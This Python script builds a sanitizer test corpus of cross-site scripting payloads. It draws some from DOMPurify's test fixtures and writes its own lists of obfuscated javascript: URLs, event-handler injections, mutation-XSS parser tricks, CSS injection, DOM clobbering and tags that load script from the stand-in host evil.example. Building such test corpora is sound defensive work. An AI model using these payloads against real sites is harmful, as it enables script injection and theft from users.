"""
Writes tests/data/attacks.txt, HTML that tries to get a script past a cleaner:

    python3 -I tools/attacks.py <DOMPurify>/test/fixtures/expect.mjs

A line is [where it's from, the HTML], as JSON. "purify" are the payloads of
DOMPurify's own tests (github.com/cure53/DOMPurify, Apache-2.0 or MPL-2.0; here
under Apache-2.0). "ours" are written here, a line or a few for each known trick.
"""

import json
import os
import re
import sys

out = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "tests", "data", "attacks.txt")

SCHEMES = ["javascript:x()", "JaVaScRiPt:x()", " javascript:x()", "\x01javascript:x()", "java\tscript:x()", "java\nscript:x()",
           "java\r\nscript:x()", "javascript&#58;x()", "javascript&colon;x()", "&#106;avascript:x()", "&#x6A;avascript:x()",
           "&#0000106avascript:x()", "java&#9;script:x()", "java&Tab;script:x()", "java&NewLine;script:x()", "vbscript:x()",
           "data:text/html,<script>x()</script>", "data:text/html;base64,PHNjcmlwdD4=", "DATA:image/svg+xml,<svg onload=x()>",
           "livescript:x()", "blob:x", "view-source:javascript:x()", "feed:javascript:x()", "jar:javascript:x()!/", "\u00a0javascript:x()",
           "\u2028javascript:x()", "javascript\u200b:x()", "javascript\x00:x()", "ｊavascript:x()", "java\\script:x()", "/\tjavascript:x()",
           "&#14;javascript:x()", "javascript://%0ax()", "JAVASCRIPT&NewLine;:x()", ":javascript:x()"]
HOLDERS = ["<a href=\"{}\">y</a>", "<img src=\"{}\">", "<q cite=\"{}\">y</q>", "<img srcset=\"{} 1x\">", "<table background=\"{}\">",
           "<form action=\"{}\"><button formaction=\"{}\">y</button></form>", "<iframe src=\"{}\"></iframe>", "<video poster=\"{}\">",
           "<object data=\"{}\"></object>", "<embed src=\"{}\">", "<a xlink:href=\"{}\">y</a>", "<svg><a xlink:href=\"{}\">y</a></svg>",
           "<math href=\"{}\">y</math>", "<base href=\"{}\">", "<link rel=stylesheet href=\"{}\">",
           "<meta http-equiv=refresh content=\"0;url={}\">", "<body background=\"{}\">", "<div style=\"background:url({})\">y</div>"]
OTHERS = [
    "<script>x()</script>", "<ScRiPt>x()</sCrIpT>", "<script/x>x()</script>", "<script\n>x()</script\n>", "<<script>x()//<</script>",
    "<script src=//evil.example></script>", "<scr<script>ipt>x()</scr</script>ipt>", "<script>x()", "</script><script>x()</script>",
    "<img src=x onerror=x()>", "<img src=x OnErRoR=x()>", "<img/src=x/onerror=x()>", "<img src=x onerror\n=\nx()>", "<img src=x onerror&#61;x()>",
    "<img src=\"x\"onerror=\"x()\">", "<img src=`x`onerror=x()>", "<img \x0conerror=x() src=x>", "<img src=x \x00onerror=x()>", "<img \"\"\"><script>x()</script>\">",
    "<body onload=x()>", "<svg onload=x()>", "<svg/onload=x()>", "<details open ontoggle=x()>", "<input autofocus onfocus=x()>", "<select autofocus onfocus=x()>",
    "<video><source onerror=x()>", "<marquee onstart=x()>", "<div onmouseover=x()>y</div>", "<a onclick=x() href=/>y</a>", "<b ONMOUSEOVER=x()>y</b>",
    "<p title=\"</p><script>x()</script>\">y</p>", "<p title='\"><script>x()</script>'>y</p>", "<p title=`<script>x()</script>`>y</p>",
    "<!--><script>x()</script>-->", "<!---><script>x()</script>-->", "<!-- --!><script>x()</script>-->", "<!--<script>x()</script>", "<! foo=\"><script>x()</script>\">",
    "<? foo=\"><script>x()</script>\">", "<!--[if gte IE 4]><script>x()</script><![endif]-->", "<![CDATA[<script>x()</script>]]>", "</ foo=\"><script>x()</script>\">",
    "<noscript><p title=\"</noscript><img src=x onerror=x()>\"></noscript>", "<noembed><img title=\"</noembed><img src=x onerror=x()>\"></noembed>",
    "<noframes><p title=\"</noframes><script>x()</script>\"></noframes>", "<textarea><p title=\"</textarea><img src=x onerror=x()>\"></textarea>",
    "<title><p title=\"</title><img src=x onerror=x()>\"></title>", "<xmp><p title=\"</xmp><img src=x onerror=x()>\"></xmp>", "<plaintext><img src=x onerror=x()>",
    "<style><p title=\"</style><img src=x onerror=x()>\"></style>", "<style>@import 'https://evil.example/x.css';</style>", "<iframe><p title=\"</iframe><img src=x onerror=x()>\"></iframe>",
    "<iframe srcdoc=\"<script>x()</script>\"></iframe>", "<template><script>x()</script></template>", "<template><style></template><img src=x onerror=x()></style>",
    "<svg><style><img src=x onerror=x()></style></svg>", "<svg><p><style><img title=\"</style><img src=x onerror=x()>\">", "<svg></p><style><a id=\"</style><img src=x onerror=x()>\">",
    "<svg><desc><style><img title=\"</style><img src=x onerror=x()>\"></desc></svg>", "<svg><foreignObject><p><style><img title=\"</style><img src=x onerror=x()>\"></foreignObject></svg>",
    "<svg><title><style><img title=\"</style><img src=x onerror=x()>\"></title></svg>", "<svg><![CDATA[><img src=x onerror=x()>]]></svg>",
    "<math><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src=x onerror=x()&gt;\">", "<math><mi><table><mglyph><svg><mtext><style><path id=\"</style><img onerror=x() src>\">",
    "<form><math><mtext></form><form><mglyph><style></math><img src onerror=x()>", "<math><annotation-xml encoding=\"text/html\"><style><img title=\"</style><img src=x onerror=x()>\"></annotation-xml></math>",
    "<math><annotation-xml encoding=x><p><style><img title=\"</style><img src=x onerror=x()>\"></annotation-xml></math>", "<table><math><td><style><img title=\"</style><img src=x onerror=x()>\"></math></table>",
    "<svg><use href=\"data:image/svg+xml,<svg id='x' xmlns='http://www.w3.org/2000/svg'><script>x()</script></svg>#x\"/></svg>", "<svg><animate attributeName=href values=javascript:x() /><a><text>y</text></a></svg>",
    "<svg><set attributeName=onmouseover to=x()></svg>", "<svg><script href=//evil.example></script></svg>", "<svg><image href=x onerror=x()></svg>",
    "<div style=\"width:expression(x())\">y</div>", "<div style=\"-moz-binding:url(//evil.example/x)\">y</div>", "<div style=\"color:red;background:u\\72l(//evil.example)\">y</div>",
    "<div style=\"color:red/*\">y</div><div style=\"*/;x\">", "<div style=\"behavior:url(#default#time2)\">y</div>", "<div style=\"position:fixed;top:0;left:0;width:100%;height:100%\">y</div>",
    "<a href=\"//evil.example\">y</a>", "<a href=\"/\\evil.example\">y</a>", "<a href=\"https:evil.example\">y</a>", "<a href=\"https://a@evil.example\">y</a>", "<a target=_blank href=https://evil.example>y</a>",
    "<img name=getElementById src=x>", "<form id=x><input name=attributes><input name=attributes></form>", "<a id=cookie name=cookie href=/>y</a>", "<img id=currentScript name=currentScript>",
    "<object data=x.swf></object>", "<applet code=x></applet>", "<embed src=x.swf allowscriptaccess=always>", "<isindex type=image src=1 onerror=x()>", "<keygen autofocus onfocus=x()>",
    "<button popovertarget=x>y</button><xss popover id=x onbeforetoggle=x()>y</xss>", "<x onclick=x()>y</x>", "<x-y onclick=x() is=x>y</x-y>", "<div is=x-y>y</div>",
    "<a href=\"javascript:x()\"", "<a href='javascript:x()", "<img src=x onerror=x()", "<a href=/ \" onclick=x()>y</a>", "<a/href=\"/\"/onclick=x()>y</a>", "<a href=\"/\"title=\"\"onclick=\"x()\">y</a>",
    "&lt;script&gt;x()&lt;/script&gt;", "&amp;lt;script&amp;gt;x()", "&#60;script&#62;x()&#60;/script&#62;", "\\x3cscript\\x3ex()", "%3Cscript%3Ex()%3C/script%3E", "+ADw-script+AD4-x()+ADw-/script+AD4-",
    "<select><style></select><img src=x onerror=x()></style></select>", "<select><template><style><!--</style><a rel=\"--></style></template></select><img id=x src onerror=x()>\"></template></select>",
    "<table><td><a><svg><desc></table><img src=x onerror=x()></desc></svg>", "<a><table><a><img src=x onerror=x()>", "<b><p><b><p><b><p><img src=x onerror=x()>",
]


def payloads(path):
    text = open(path, encoding="utf-8").read()
    for found in re.finditer(r'"?payload"?\s*:\s*("(?:[^"\\]|\\.)*")', text):
        literal = re.sub(r"\\x([0-9a-fA-F]{2})", r"\\u00\1", found.group(1)).replace("\\'", "'").replace("\t", "\\t")
        yield json.loads(literal)


def main():
    lines = []
    for payload in payloads(sys.argv[1]):
        try:
            payload.encode("utf-8")
        except UnicodeEncodeError:
            continue
        lines.append(["purify", payload])
    for holder in HOLDERS:
        for scheme in SCHEMES:
            lines.append(["ours", holder.replace("{}", scheme.replace('"', "&quot;"))])
    lines += [["ours", text] for text in OTHERS]
    with open(out, "w", encoding="utf-8", newline="\n") as f:
        for line in lines:
            f.write(json.dumps(line, ensure_ascii=True) + "\n")
    print(sum(line[0] == "purify" for line in lines), "of DOMPurify,", sum(line[0] == "ours" for line in lines), "of ours")


main()
